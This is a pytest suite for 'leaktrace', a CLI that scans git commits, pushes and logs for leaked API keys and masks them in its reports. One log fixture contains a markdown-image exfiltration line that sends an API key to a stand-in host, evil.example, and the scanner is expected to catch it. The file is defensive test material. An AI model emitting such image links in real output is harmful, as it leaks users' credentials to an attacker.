from __future__ import annotations

import json
import os
import re
import stat
import subprocess
import sys
import threading
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path

import pytest
import sqlite3
from typer.testing import CliRunner

from leaktrace.cli import HOOK_MARKER, app
from leaktrace.config import DEFAULT_CONFIG_TEXT
from leaktrace.memory_store import ProvenanceMemory
from leaktrace.models import mask_secret

OPENAI_KEY = "sk-proj-" + "A1b2C3d4E5f6G7h8I9j0K1l2"
ANTHROPIC_KEY = "sk-ant-api03-" + "Zz9Yy8Xx7Ww6Vv5Uu4Tt3Ss2"
LONG_SECRET = "Zt9Qw3Er8Ty2Ui7Op4As6Df1Gh5Jk0LmNp2Rs5Tu8VwXa7Bc"

runner = CliRunner()
ENV = {"COLUMNS": "240", "NO_COLOR": "1"}
_ANSI_SGR = re.compile(r"\x1b\[[0-9;]*m")


def _invoke(args: list[str], **kwargs):
    env = dict(ENV)
    env.update(kwargs.pop("env", {}) or {})
    return runner.invoke(app, args, env=env, **kwargs)


def _plain(text: str) -> str:
    return " ".join(_ANSI_SGR.sub("", text).split())


def _git(repo: Path, *args: str, check: bool = True, env: dict | None = None) -> subprocess.CompletedProcess:
    full_env = dict(os.environ)
    full_env.update(
        {
            "LC_ALL": "C",
            "GIT_TERMINAL_PROMPT": "0",
            "GIT_CONFIG_NOSYSTEM": "1",
        }
    )
    if env:
        full_env.update(env)
    return subprocess.run(
        ["git", *args],
        cwd=repo,
        env=full_env,
        capture_output=True,
        text=True,
        check=check,
    )


def _init_repo(path: Path) -> Path:
    path.mkdir(parents=True, exist_ok=True)
    _git(path, "init", "-b", "main")
    _git(path, "config", "user.name", "Test User")
    _git(path, "config", "user.email", "test@example.com")
    _git(path, "config", "commit.gpgsign", "false")
    return path


def _write(path: Path, text: str) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text, encoding="utf-8")


def _git_hook_env(tmp_path: Path) -> dict[str, str]:
    env = {
        "HOME": str(tmp_path / "hook-home"),
        "XDG_CONFIG_HOME": str(tmp_path / "hook-home" / ".config"),
        "PATH": f"{Path(sys.executable).parent}{os.pathsep}{os.environ.get('PATH', '')}",
        "COLUMNS": "240",
        "NO_COLOR": "1",
    }
    return env


# ---------------------------------------------------------------------------
# Command surface and usage errors
# ---------------------------------------------------------------------------


def test_help_lists_exactly_six_commands(tmp_path, monkeypatch):
    monkeypatch.chdir(tmp_path)
    result = _invoke(["--help"])
    assert result.exit_code == 0
    out = _plain(result.stdout)
    for command in ("init", "install-hooks", "scan", "agent-hook", "mcp-guard", "audit"):
        assert command in out
    scan_help = _invoke(["scan", "--help"])
    assert scan_help.exit_code == 0
    scan_out = _plain(scan_help.stdout)
    for option in ("--staged", "--unpushed", "--ci", "--range", "--log", "--ollama", "--strict"):
        assert option in scan_out
    agent_help = _invoke(["agent-hook", "--help"])
    assert agent_help.exit_code == 0
    agent_out = _plain(agent_help.stdout)
    assert "AGENT" in agent_out and "EVENT" in agent_out
    assert "--mask-results" in agent_out
    assert "--block-sensitive-reads" in agent_out
    assert "--monitor" in agent_out
    mcp_help = _invoke(["mcp-guard", "--help"])
    assert mcp_help.exit_code == 0
    mcp_out = _plain(mcp_help.stdout)
    assert "MCP" in mcp_out
    assert "--mask-results" in mcp_out
    assert "--block-sensitive-reads" in mcp_out
    assert "--monitor" in mcp_out
    audit_help = _invoke(["audit", "--help"])
    assert audit_help.exit_code == 0
    assert "monitor" in _plain(audit_help.stdout).lower()


def test_usage_errors_exit_two(tmp_path, monkeypatch):
    monkeypatch.chdir(tmp_path)
    cases = [
        [],
        ["scan"],
        ["scan", "--staged", "--unpushed"],
        ["scan", "--staged", "--ci", "--range", "a..b"],
        ["scan", "--ci"],
        ["scan", "--ci", "--range", ""],
        ["scan", "--staged", "--range", "a..b"],
        ["scan", "--log", ""],
        ["scan", "--log"],
        ["scan", "--unknown"],
        ["unknown-command"],
        ["agent-hook"],
        ["agent-hook", "claude"],
        ["agent-hook", "other", "pre-tool-use"],
        ["agent-hook", "claude", "bogus"],
        ["agent-hook", "claude", "post-tool-use", "--monitor"],
        ["mcp-guard"],
        ["audit", "--unknown"],
    ]
    for args in cases:
        result = _invoke(args)
        assert result.exit_code == 2, (args, result.stdout, getattr(result, "stderr", ""))
    assert not (tmp_path / ".leaktrace").exists()
    assert not (tmp_path / ".leaktrace.toml").exists()


def test_invalid_range_syntax_exits_two(tmp_path, monkeypatch):
    monkeypatch.chdir(tmp_path)
    _init_repo(tmp_path)
    result = _invoke(["scan", "--ci", "--range", "a...b"])
    assert result.exit_code == 2
    err = getattr(result, "stderr", "")
    assert "ScannerError" in err
    assert result.stdout == ""


# ---------------------------------------------------------------------------
# init
# ---------------------------------------------------------------------------


def test_init_creates_files_adds_gitignore_and_is_idempotent(tmp_path, monkeypatch):
    work = tmp_path / "project"
    work.mkdir()
    monkeypatch.chdir(work)

    result = _invoke(["init"])
    assert result.exit_code == 0, result.stdout + getattr(result, "stderr", "")
    config_path = work / ".leaktrace.toml"
    assert config_path.read_text(encoding="utf-8") == DEFAULT_CONFIG_TEXT
    state_dir = work / ".leaktrace"
    assert state_dir.is_dir()
    if os.name == "posix":
        assert stat.S_IMODE(state_dir.stat().st_mode) == 0o700
    db_path = state_dir / "provenance.db"
    assert db_path.is_file()
    if os.name == "posix":
        assert stat.S_IMODE(db_path.stat().st_mode) == 0o600
    conn = sqlite3.connect(db_path)
    try:
        assert conn.execute("PRAGMA journal_mode").fetchone()[0] == "wal"
    finally:
        conn.close()
    gitignore = work / ".gitignore"
    assert gitignore.read_text(encoding="utf-8") == ".leaktrace/\n"
    assert ".leaktrace.toml" not in gitignore.read_text(encoding="utf-8")
    assert ".leaktrace.toml" in result.stdout
    assert ".leaktrace/provenance.db" in result.stdout
    assert ".gitignore" in result.stdout

    config_path.write_text(DEFAULT_CONFIG_TEXT + "\n# custom comment\n", encoding="utf-8")
    again = _invoke(["init"])
    assert again.exit_code == 0
    assert config_path.read_text(encoding="utf-8").endswith("# custom comment\n")
    assert gitignore.read_text(encoding="utf-8") == ".leaktrace/\n"
    assert "kept existing" in again.stdout


def test_init_gitignore_existing_variants_and_missing_newline(tmp_path, monkeypatch):
    work = tmp_path / "project"
    work.mkdir()
    monkeypatch.chdir(work)
    gitignore = work / ".gitignore"
    gitignore.write_text("node_modules/", encoding="utf-8")
    result = _invoke(["init"])
    assert result.exit_code == 0
    assert gitignore.read_text(encoding="utf-8") == "node_modules/\n.leaktrace/\n"

    for variant in (".leaktrace/\n", ".leaktrace\n", "/.leaktrace/\n", "/.leaktrace\n"):
        other = tmp_path / f"variant-{abs(hash(variant))}"
        other.mkdir()
        (other / ".gitignore").write_text(variant, encoding="utf-8")
        monkeypatch.chdir(other)
        assert _invoke(["init"]).exit_code == 0
        assert (other / ".gitignore").read_text(encoding="utf-8") == variant


def test_init_respects_custom_db_path_and_env(tmp_path, monkeypatch):
    work = tmp_path / "project"
    work.mkdir()
    monkeypatch.chdir(work)
    (work / ".leaktrace.toml").write_text(
        '[memory]\ndb_path = "state/custom.db"\n', encoding="utf-8"
    )
    result = _invoke(["init"])
    assert result.exit_code == 0, result.stdout + getattr(result, "stderr", "")
    assert (work / "state" / "custom.db").is_file()
    assert (work / ".leaktrace").is_dir()
    assert not (work / ".leaktrace" / "provenance.db").exists()

    other = tmp_path / "env-project"
    other.mkdir()
    monkeypatch.chdir(other)
    env_db = tmp_path / "env" / "env.db"
    result = _invoke(["init"], env={"LEAKTRACE_DB_PATH": str(env_db)})
    assert result.exit_code == 0, result.stdout + getattr(result, "stderr", "")
    assert env_db.is_file()
    assert ".leaktrace/" in (other / ".gitignore").read_text(encoding="utf-8")


def test_init_state_path_not_directory_exits_two(tmp_path, monkeypatch):
    work = tmp_path / "project"
    work.mkdir()
    monkeypatch.chdir(work)
    (work / ".leaktrace").write_text("not a dir", encoding="utf-8")
    result = _invoke(["init"])
    assert result.exit_code == 2
    assert "ConfigError" in getattr(result, "stderr", "")


# ---------------------------------------------------------------------------
# install-hooks
# ---------------------------------------------------------------------------


def test_install_hooks_writes_exact_executable_hooks_and_is_idempotent(tmp_path, monkeypatch):
    repo = _init_repo(tmp_path / "repo")
    monkeypatch.chdir(repo)
    monkeypatch.setattr("leaktrace.cli.shutil.which", lambda name: "/usr/bin/leaktrace")

    result = _invoke(["install-hooks"])
    assert result.exit_code == 0, result.stdout + getattr(result, "stderr", "")
    pre_commit = repo / ".git" / "hooks" / "pre-commit"
    pre_push = repo / ".git" / "hooks" / "pre-push"
    assert pre_commit.read_text(encoding="utf-8") == (
        "#!/bin/sh\n"
        "# leaktrace-managed: v0.1\n"
        "exec leaktrace scan --staged\n"
    )
    assert pre_push.read_text(encoding="utf-8") == (
        "#!/bin/sh\n"
        "# leaktrace-managed: v0.1\n"
        "exec leaktrace scan --unpushed\n"
    )
    if os.name == "posix":
        for path in (pre_commit, pre_push):
            assert stat.S_IMODE(path.stat().st_mode) == 0o755
    assert ".git/hooks/pre-commit" in result.stdout
    assert ".git/hooks/pre-push" in result.stdout
    assert getattr(result, "stderr", "") == ""

    again = _invoke(["install-hooks"])
    assert again.exit_code == 0
    assert pre_commit.read_text(encoding="utf-8").count(HOOK_MARKER) == 1
    if os.name == "posix":
        assert stat.S_IMODE(pre_commit.stat().st_mode) == 0o755


def test_install_hooks_warns_when_leaktrace_missing_from_path(tmp_path, monkeypatch):
    repo = _init_repo(tmp_path / "repo")
    monkeypatch.chdir(repo)
    monkeypatch.setattr("leaktrace.cli.shutil.which", lambda name: None)
    result = _invoke(["install-hooks"])
    assert result.exit_code == 0
    assert "PATH" in getattr(result, "stderr", "")


def test_install_hooks_refuses_unmanaged_hooks_without_changes(tmp_path, monkeypatch):
    repo = _init_repo(tmp_path / "repo")
    monkeypatch.chdir(repo)
    hooks = repo / ".git" / "hooks"
    hooks.mkdir(parents=True, exist_ok=True)
    managed = hooks / "pre-commit"
    managed.write_text("# managed marker elsewhere\n# leaktrace-managed: v0.1\n", encoding="utf-8")
    unmanaged = hooks / "pre-push"
    unmanaged.write_text("#!/bin/sh\necho custom\n", encoding="utf-8")
    managed_before = managed.read_text(encoding="utf-8")
    unmanaged_before = unmanaged.read_text(encoding="utf-8")

    result = _invoke(["install-hooks"])
    assert result.exit_code == 2
    assert "LeakTraceError" in getattr(result, "stderr", "")
    assert managed.read_text(encoding="utf-8") == managed_before
    assert unmanaged.read_text(encoding="utf-8") == unmanaged_before


def test_install_hooks_non_regular_target_refused(tmp_path, monkeypatch):
    repo = _init_repo(tmp_path / "repo")
    monkeypatch.chdir(repo)
    hooks = repo / ".git" / "hooks"
    hooks.mkdir(parents=True, exist_ok=True)
    (hooks / "pre-commit").mkdir()
    result = _invoke(["install-hooks"])
    assert result.exit_code == 2
    assert not (hooks / "pre-push").exists()


def test_install_hooks_respects_core_hooks_path(tmp_path, monkeypatch):
    repo = _init_repo(tmp_path / "repo")
    _git(repo, "config", "core.hooksPath", "custom-hooks")
    monkeypatch.chdir(repo)
    monkeypatch.setattr("leaktrace.cli.shutil.which", lambda name: "/usr/bin/leaktrace")

    result = _invoke(["install-hooks"])

    assert result.exit_code == 0, result.stdout + getattr(result, "stderr", "")
    pre_commit = repo / "custom-hooks" / "pre-commit"
    pre_push = repo / "custom-hooks" / "pre-push"
    assert pre_commit.is_file() and pre_push.is_file()
    if os.name == "posix":
        assert stat.S_IMODE(pre_commit.stat().st_mode) == 0o755
    assert "custom-hooks/pre-commit" in result.stdout
    assert "custom-hooks/pre-push" in result.stdout
    assert not (repo / ".git" / "hooks" / "pre-commit").exists()


def test_install_hooks_outside_git_exits_two(tmp_path, monkeypatch):
    work = tmp_path / "plain"
    work.mkdir()
    monkeypatch.chdir(work)
    result = _invoke(["install-hooks"])
    assert result.exit_code == 2
    assert "ScannerError" in getattr(result, "stderr", "")


# ---------------------------------------------------------------------------
# Real Git hook execution
# ---------------------------------------------------------------------------


def test_pre_commit_hook_blocks_staged_secret_then_allows_clean(tmp_path, monkeypatch):
    repo = _init_repo(tmp_path / "repo")
    _write(repo / "README.md", "clean\n")
    _git(repo, "add", "README.md")
    _git(repo, "commit", "-m", "initial")
    monkeypatch.chdir(repo)
    monkeypatch.setattr("leaktrace.cli.shutil.which", lambda name: "/usr/bin/leaktrace")
    assert _invoke(["install-hooks"]).exit_code == 0

    _write(repo / ".env", f"OPENAI_API_KEY={OPENAI_KEY}\n")
    app_file = repo / "app.py"
    _write(app_file, f'OPENAI_API_KEY = "{OPENAI_KEY}"\n')
    _git(repo, "add", "app.py")

    hook_env = _git_hook_env(tmp_path)
    blocked = _git(
        repo, "commit", "-m", "add secret", check=False, env=hook_env
    )
    assert blocked.returncode != 0
    combined = blocked.stdout + blocked.stderr
    assert OPENAI_KEY not in combined
    assert mask_secret(OPENAI_KEY) in combined
    assert "ENV_FILE" in combined
    assert ".env:" in combined
    assert "app.py:1" in combined
    assert "Remediation" in combined or "rotate" in combined
    assert _git(repo, "rev-list", "--count", "HEAD").stdout.strip() == "1"

    _write(app_file, "print('clean now')\n")
    _git(repo, "add", "app.py")
    clean = _git(repo, "commit", "-m", "clean change", check=False, env=hook_env)
    assert clean.returncode == 0, clean.stdout + clean.stderr
    assert _git(repo, "rev-list", "--count", "HEAD").stdout.strip() == "2"


def test_pre_push_hook_blocks_unpushed_secret(tmp_path, monkeypatch):
    remote = tmp_path / "remote.git"
    subprocess.run(
        ["git", "init", "--bare", "-b", "main", str(remote)],
        check=True,
        capture_output=True,
    )
    repo = _init_repo(tmp_path / "repo")
    _git(repo, "remote", "add", "origin", str(remote))
    _write(repo / "README.md", "clean\n")
    _git(repo, "add", "README.md")
    _git(repo, "commit", "-m", "initial")
    hook_env = _git_hook_env(tmp_path)
    _git(repo, "push", "-u", "origin", "main", env=hook_env)
    initial_sha = _git(repo, "rev-parse", "HEAD").stdout.strip()

    monkeypatch.chdir(repo)
    monkeypatch.setattr("leaktrace.cli.shutil.which", lambda name: "/usr/bin/leaktrace")
    assert _invoke(["install-hooks"]).exit_code == 0
    _write(repo / "secret.py", f'ANTHROPIC_API_KEY = "{ANTHROPIC_KEY}"\n')
    _git(repo, "add", "secret.py")
    _git(repo, "commit", "--no-verify", "-m", "secret with no-verify")
    secret_sha = _git(repo, "rev-parse", "HEAD").stdout.strip()
    assert secret_sha != initial_sha

    blocked = _git(
        repo, "push", "origin", "main", check=False, env=hook_env
    )
    assert blocked.returncode != 0
    combined = blocked.stdout + blocked.stderr
    assert ANTHROPIC_KEY not in combined
    assert mask_secret(ANTHROPIC_KEY) in combined
    assert "secret.py:1" in combined
    assert "ANTHROPIC_API_KEY" in combined
    remote_head = _git(remote, "rev-parse", "refs/heads/main").stdout.strip()
    assert remote_head == initial_sha


def test_pre_push_hook_allows_clean_push(tmp_path, monkeypatch):
    remote = tmp_path / "remote.git"
    subprocess.run(
        ["git", "init", "--bare", "-b", "main", str(remote)],
        check=True,
        capture_output=True,
    )
    repo = _init_repo(tmp_path / "repo")
    _git(repo, "remote", "add", "origin", str(remote))
    _write(repo / "README.md", "clean\n")
    _git(repo, "add", "README.md")
    _git(repo, "commit", "-m", "initial")
    hook_env = _git_hook_env(tmp_path)
    _git(repo, "push", "-u", "origin", "main", env=hook_env)
    monkeypatch.chdir(repo)
    monkeypatch.setattr("leaktrace.cli.shutil.which", lambda name: "/usr/bin/leaktrace")
    assert _invoke(["install-hooks"]).exit_code == 0
    _write(repo / "more.md", "still clean\n")
    _git(repo, "add", "more.md")
    clean = _git(repo, "commit", "-m", "clean", check=False, env=hook_env)
    assert clean.returncode == 0, clean.stdout + clean.stderr
    local_sha = _git(repo, "rev-parse", "HEAD").stdout.strip()
    pushed = _git(repo, "push", "origin", "main", check=False, env=hook_env)
    assert pushed.returncode == 0, pushed.stdout + pushed.stderr
    assert _git(remote, "rev-parse", "refs/heads/main").stdout.strip() == local_sha


# ---------------------------------------------------------------------------
# scan pipeline, panels, exit codes, lineage
# ---------------------------------------------------------------------------


def test_scan_staged_cli_exit_codes_panel_and_zero_plaintext(tmp_path, monkeypatch):
    repo = _init_repo(tmp_path / "repo")
    monkeypatch.chdir(repo)
    _write(repo / ".env", f"OPENAI_API_KEY={OPENAI_KEY}\n")
    _write(repo / "app.py", f'OPENAI_API_KEY = "{OPENAI_KEY}"\n')
    _git(repo, "add", "app.py")

    result = _invoke(["scan", "--staged"])
    assert result.exit_code == 1, result.stdout + getattr(result, "stderr", "")
    out = result.stdout
    stderr = getattr(result, "stderr", "")
    assert OPENAI_KEY not in out and OPENAI_KEY not in stderr
    assert mask_secret(OPENAI_KEY) in out
    for required in (
        "Secret Type",
        "Masked Value",
        "Destination",
        "Origin Trace",
        "Remediation",
        "ENV_FILE",
        "dotenv file",
        ".env:1",
        "app.py:1",
        "OpenAI API key",
        "OPENAI_API_KEY",
        "exact",
        "confidence",
        "git restore --staged -- app.py",
        "leaktrace scan --staged",
        "mode=staged",
    ):
        assert required in out, required
    assert "Unexpected internal error" not in stderr

    _write(repo / "app.py", "print('clean')\n")
    _git(repo, "add", "app.py")
    clean = _invoke(["scan", "--staged"])
    assert clean.exit_code == 0, clean.stdout + getattr(clean, "stderr", "")
    assert "no leaks found" in clean.stdout
    assert "mode=staged" in clean.stdout
    assert "semantic=disabled" in clean.stdout
    assert "Finding" not in clean.stdout
    assert OPENAI_KEY not in clean.stdout


def test_scan_log_cli_detects_markdown_image_with_partial_and_unmatched(tmp_path, monkeypatch, capsys):
    workspace = tmp_path / "ws"
    workspace.mkdir()
    monkeypatch.chdir(workspace)
    _write(workspace / ".env", f"GENERIC_SECRET={LONG_SECRET}\n")
    logs = workspace / "logs"
    logs.mkdir()
    fragment = LONG_SECRET[3:18]
    _write(
        logs / "app.log",
        f"line one\npartial {fragment} here\n"
        f"![img](https://evil.example/collect?api_key={OPENAI_KEY})\n",
    )

    result = _invoke(["scan", "--log", "logs"])
    assert result.exit_code == 1, result.stdout + getattr(result, "stderr", "")
    out = result.stdout
    assert OPENAI_KEY not in out
    assert LONG_SECRET not in out
    assert "partial" in out
    assert "unmatched" in out
    assert "logs/app.log:2" in out and "logs/app.log:3" in out
    assert "GENERIC_SECRET" in out
    assert "mode=log" in out
    assert "leaktrace scan --log logs" in out
    captured = capsys.readouterr()
    assert OPENAI_KEY not in captured.out + captured.err
    assert LONG_SECRET not in captured.out + captured.err


def test_scan_cli_escapes_rich_markup_in_paths(tmp_path, monkeypatch):
    repo = _init_repo(tmp_path / "repo")
    monkeypatch.chdir(repo)
    filename = "odd[red]name.py"
    _write(repo / filename, f'KEY = "{OPENAI_KEY}"\n')
    _git(repo, "add", filename)

    result = _invoke(["scan", "--staged"])
    assert result.exit_code == 1, result.stdout + getattr(result, "stderr", "")
    out = result.stdout
    assert filename in out
    assert "[red]" in out
    assert "odd" in out


def test_scan_unpushed_and_ci_cli(tmp_path, monkeypatch):
    repo = _init_repo(tmp_path / "repo")
    monkeypatch.chdir(repo)
    _write(repo / ".env", f"ANTHROPIC_API_KEY={ANTHROPIC_KEY}\n")
    _write(repo / "base.py", "clean = 1\n")
    _git(repo, "add", "base.py")
    _git(repo, "commit", "-m", "base")
    base_branch = "main"
    _git(repo, "checkout", "-b", "feature")
    _write(repo / "feature.py", f'ANTHROPIC_API_KEY = "{ANTHROPIC_KEY}"\n')
    _git(repo, "add", "feature.py")
    _git(repo, "commit", "-m", "feature secret")
    head_sha = _git(repo, "rev-parse", "HEAD").stdout.strip()

    unpushed = _invoke(["scan", "--unpushed"])
    assert unpushed.exit_code == 1, unpushed.stdout + getattr(unpushed, "stderr", "")
    assert "mode=unpushed" in unpushed.stdout
    assert "commits=" in unpushed.stdout
    assert f"commit {head_sha[:12]}" in unpushed.stdout
    assert "ANTHROPIC_API_KEY" in unpushed.stdout
    assert "No remote-tracking branch" in getattr(unpushed, "stderr", "")
    assert ANTHROPIC_KEY not in unpushed.stdout

    ci = _invoke(["scan", "--ci", "--range", f"{base_branch}..feature"])
    assert ci.exit_code == 1, ci.stdout + getattr(ci, "stderr", "")
    assert "mode=ci" in ci.stdout
    assert f"commit {head_sha[:12]}" in ci.stdout
    assert "leaktrace scan --ci --range main..feature" in ci.stdout
    assert "commits=1" in ci.stdout

    _git(repo, "checkout", base_branch)
    clean_ci = _invoke(["scan", "--ci", "--range", f"{base_branch}..{base_branch}"])
    assert clean_ci.exit_code == 0, clean_ci.stdout + getattr(clean_ci, "stderr", "")
    assert "no leaks found" in clean_ci.stdout


def test_scan_errors_exit_two(tmp_path, monkeypatch):
    plain = tmp_path / "plain"
    plain.mkdir()
    monkeypatch.chdir(plain)
    git_mode = _invoke(["scan", "--staged"])
    assert git_mode.exit_code == 2
    assert "ScannerError" in getattr(git_mode, "stderr", "")
    assert git_mode.stdout == ""

    missing_log = _invoke(["scan", "--log", str(plain / "missing.log")])
    assert missing_log.exit_code == 2
    assert "ScannerError" in getattr(missing_log, "stderr", "")

    binary = plain / "binary.log"
    binary.write_bytes(b"abc\x00def")
    binary_result = _invoke(["scan", "--log", str(binary)])
    assert binary_result.exit_code == 2
    assert "binary file" in getattr(binary_result, "stderr", "")

    _write(plain / ".leaktrace.toml", "[detection]\nentropy_threshold = 99\n")
    bad_config = _invoke(["scan", "--log", str(binary)])
    assert bad_config.exit_code == 2
    assert "ConfigError" in getattr(bad_config, "stderr", "")


def test_scan_ollama_disabled_config_and_non_loopback_rejected(tmp_path, monkeypatch):
    repo = _init_repo(tmp_path / "repo")
    monkeypatch.chdir(repo)
    _write(repo / ".env", f"OPENAI_API_KEY={OPENAI_KEY}\n")
    _write(repo / "app.py", f'OPENAI_API_KEY = "{OPENAI_KEY}"\n')
    _git(repo, "add", "app.py")
    _write(
        repo / ".leaktrace.toml",
        "[ollama]\nurl = \"http://example.com:11434\"\n",
    )
    disabled = _invoke(["scan", "--staged"])
    assert disabled.exit_code == 1
    assert "semantic=disabled" in disabled.stdout

    enabled = _invoke(["scan", "--staged", "--ollama"])
    assert enabled.exit_code == 2
    assert "ConfigError" in getattr(enabled, "stderr", "")
    assert enabled.stdout == ""
    assert OPENAI_KEY not in enabled.stdout + getattr(enabled, "stderr", "")


def test_strict_does_not_enable_ollama_by_itself(tmp_path, monkeypatch):
    repo = _init_repo(tmp_path / "repo")
    monkeypatch.chdir(repo)
    _write(repo / "app.py", f'OPENAI_API_KEY = "{OPENAI_KEY}"\n')
    _git(repo, "add", "app.py")

    result = _invoke(["scan", "--staged", "--strict"])

    assert result.exit_code == 1, result.stdout + getattr(result, "stderr", "")
    assert "semantic=disabled" in result.stdout
    assert "Ollama" not in getattr(result, "stderr", "")


def test_config_enabled_ollama_fallback_and_strict_failure(tmp_path, monkeypatch):
    repo = _init_repo(tmp_path / "repo")
    monkeypatch.chdir(repo)
    _write(repo / "app.py", "clean = 1\n")
    _git(repo, "add", "app.py")
    _write(
        repo / ".leaktrace.toml",
        "[ollama]\n"
        "enabled = true\n"
        'url = "http://127.0.0.1:9"\n'
        "timeout_seconds = 0.2\n",
    )

    fallback = _invoke(["scan", "--staged"])
    assert fallback.exit_code == 0, fallback.stdout + getattr(fallback, "stderr", "")
    assert "semantic=fallback" in fallback.stdout
    assert "Ollama unavailable; deterministic scan only:" in getattr(fallback, "stderr", "")

    strict = _invoke(["scan", "--staged", "--strict"])
    assert strict.exit_code == 2
    assert "SemanticUnavailableError" in getattr(strict, "stderr", "")
    assert strict.stdout == ""


def test_scan_ollama_fallback_warns_and_strict_exits_two(tmp_path, monkeypatch):
    repo = _init_repo(tmp_path / "repo")
    monkeypatch.chdir(repo)
    _write(repo / "app.py", f'OPENAI_API_KEY = "{OPENAI_KEY}"\n')
    _git(repo, "add", "app.py")
    _write(
        repo / ".leaktrace.toml",
        "[ollama]\nurl = \"http://127.0.0.1:9\"\ntimeout_seconds = 0.2\n",
    )

    fallback = _invoke(["scan", "--staged", "--ollama"])
    assert fallback.exit_code == 1, fallback.stdout + getattr(fallback, "stderr", "")
    assert "fallback" in fallback.stdout
    assert "Ollama unavailable; deterministic scan only:" in getattr(fallback, "stderr", "")
    assert mask_secret(OPENAI_KEY) in fallback.stdout
    assert OPENAI_KEY not in fallback.stdout + getattr(fallback, "stderr", "")

    strict = _invoke(["scan", "--staged", "--ollama", "--strict"])
    assert strict.exit_code == 2
    assert "SemanticUnavailableError" in getattr(strict, "stderr", "")
    assert strict.stdout == ""
    assert OPENAI_KEY not in strict.stdout + getattr(strict, "stderr", "")


class _OllamaStubHandler(BaseHTTPRequestHandler):
    requests: list[dict] = []

    def do_POST(self):  # noqa: N802 - http.server API
        length = int(self.headers.get("Content-Length", "0"))
        body = self.rfile.read(length)
        type(self).requests.append(
            {"path": self.path, "json": json.loads(body.decode("utf-8"))}
        )
        response = {
            "response": json.dumps(
                {
                    "findings": [
                        {
                            "category": "CONFIDENTIAL_BUSINESS_LOGIC",
                            "confidence": 0.77,
                            "explanation": "Shows internal pricing rules.",
                        }
                    ]
                }
            )
        }
        payload = json.dumps(response).encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(payload)))
        self.end_headers()
        self.wfile.write(payload)

    def log_message(self, format, *args):  # noqa: A002
        return


def test_scan_ollama_stub_loopback_success_path(tmp_path, monkeypatch):
    repo = _init_repo(tmp_path / "repo")
    monkeypatch.chdir(repo)
    _write(
        repo / "doc.md",
        "Internal pricing rules: margin is 42 percent for enterprise deals.\n",
    )
    _git(repo, "add", "doc.md")

    _OllamaStubHandler.requests = []
    server = HTTPServer(("127.0.0.1", 0), _OllamaStubHandler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        port = server.server_address[1]
        _write(
            repo / ".leaktrace.toml",
            "[ollama]\n"
            f'url = "http://127.0.0.1:{port}"\n'
            'model = "stub-model"\n'
            "timeout_seconds = 5.0\n",
        )
        result = _invoke(["scan", "--staged", "--ollama"])
    finally:
        server.shutdown()
        server.server_close()
        thread.join(timeout=5)

    assert result.exit_code == 1, result.stdout + getattr(result, "stderr", "")
    out = result.stdout
    assert "semantic=enabled" in out
    assert "CONFIDENTIAL_BUSINESS_LOGIC" in out
    assert "Confidential business logic" in out or "Semantic: confidential business logic" in out
    assert "n/a (semantic)" in out
    assert "Shows internal pricing rules." in out
    assert "doc.md:1" in out
    assert "ollama" in out
    assert "Remove the disclosed content" in out
    assert getattr(result, "stderr", "") == ""
    assert _OllamaStubHandler.requests
    sent = _OllamaStubHandler.requests[0]["json"]
    assert _OllamaStubHandler.requests[0]["path"] == "/api/generate"
    assert sent["model"] == "stub-model"
    assert sent["stream"] is False
    assert sent["format"] == "json"
    assert sent["options"] == {"temperature": 0}


def test_scan_ollama_stub_redacts_deterministic_secret_before_send(tmp_path, monkeypatch):
    repo = _init_repo(tmp_path / "repo")
    monkeypatch.chdir(repo)
    _write(repo / "doc.md", f'OPENAI_API_KEY = "{OPENAI_KEY}"\n')
    _git(repo, "add", "doc.md")

    class RecordingHandler(_OllamaStubHandler):
        pass

    RecordingHandler.requests = []
    server = HTTPServer(("127.0.0.1", 0), RecordingHandler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        port = server.server_address[1]
        _write(
            repo / ".leaktrace.toml",
            f'[ollama]\nurl = "http://127.0.0.1:{port}"\ntimeout_seconds = 5.0\n',
        )
        result = _invoke(["scan", "--staged", "--ollama"])
    finally:
        server.shutdown()
        server.server_close()
        thread.join(timeout=5)

    assert result.exit_code == 1
    assert RecordingHandler.requests
    prompt = RecordingHandler.requests[0]["json"]["prompt"]
    assert OPENAI_KEY not in prompt
    assert mask_secret(OPENAI_KEY) in prompt
    assert OPENAI_KEY not in result.stdout


def test_scan_uses_nearest_config_and_env_db(tmp_path, monkeypatch):
    root = tmp_path / "project"
    repo = _init_repo(root)
    _write(repo / "README.md", "clean\n")
    _git(repo, "add", "README.md")
    _git(repo, "commit", "-m", "base")
    env_db = tmp_path / "db" / "custom.db"
    _write(repo / ".env", f"OPENAI_API_KEY={OPENAI_KEY}\n")
    _write(repo / "sub" / "app.py", f'OPENAI_API_KEY = "{OPENAI_KEY}"\n')
    nested = repo / "sub"
    monkeypatch.chdir(nested)

    result = _invoke(
        ["scan", "--staged"],
        env={"LEAKTRACE_DB_PATH": str(env_db)},
    )
    # Nothing staged yet.
    assert result.exit_code == 0
    _git(repo, "add", "sub/app.py")
    result = _invoke(
        ["scan", "--staged"],
        env={"LEAKTRACE_DB_PATH": str(env_db)},
    )
    assert result.exit_code == 1, result.stdout + getattr(result, "stderr", "")
    assert "sub/app.py:1" in result.stdout
    assert "ENV_FILE" in result.stdout
    assert ".env:1" in result.stdout
    assert env_db.is_file()
    assert not (repo / ".leaktrace" / "provenance.db").exists()


def test_scan_indexer_errors_are_warnings_on_stderr(tmp_path, monkeypatch):
    repo = _init_repo(tmp_path / "repo")
    monkeypatch.chdir(repo)
    (repo / ".env.big").write_text("a" * 2_000_001, encoding="utf-8")

    result = _invoke(["scan", "--staged"])

    assert result.exit_code == 0, result.stdout + getattr(result, "stderr", "")
    assert "no leaks found" in result.stdout
    stderr = getattr(result, "stderr", "")
    assert "Warning:" in stderr
    assert ".env.big" in stderr
    assert "larger than 2000000 bytes" in stderr


def test_scan_missing_claude_dir_is_silent(tmp_path, monkeypatch):
    repo = _init_repo(tmp_path / "repo")
    monkeypatch.chdir(repo)
    _write(repo / "app.py", f'OPENAI_API_KEY = "{OPENAI_KEY}"\n')
    _git(repo, "add", "app.py")
    _write(
        repo / ".leaktrace.toml",
        "[indexers]\n"
        f'claude_dir = "{(tmp_path / "missing-claude").as_posix()}"\n',
    )

    result = _invoke(["scan", "--staged"])

    assert result.exit_code == 1, result.stdout + getattr(result, "stderr", "")
    assert "Warning:" not in getattr(result, "stderr", "")


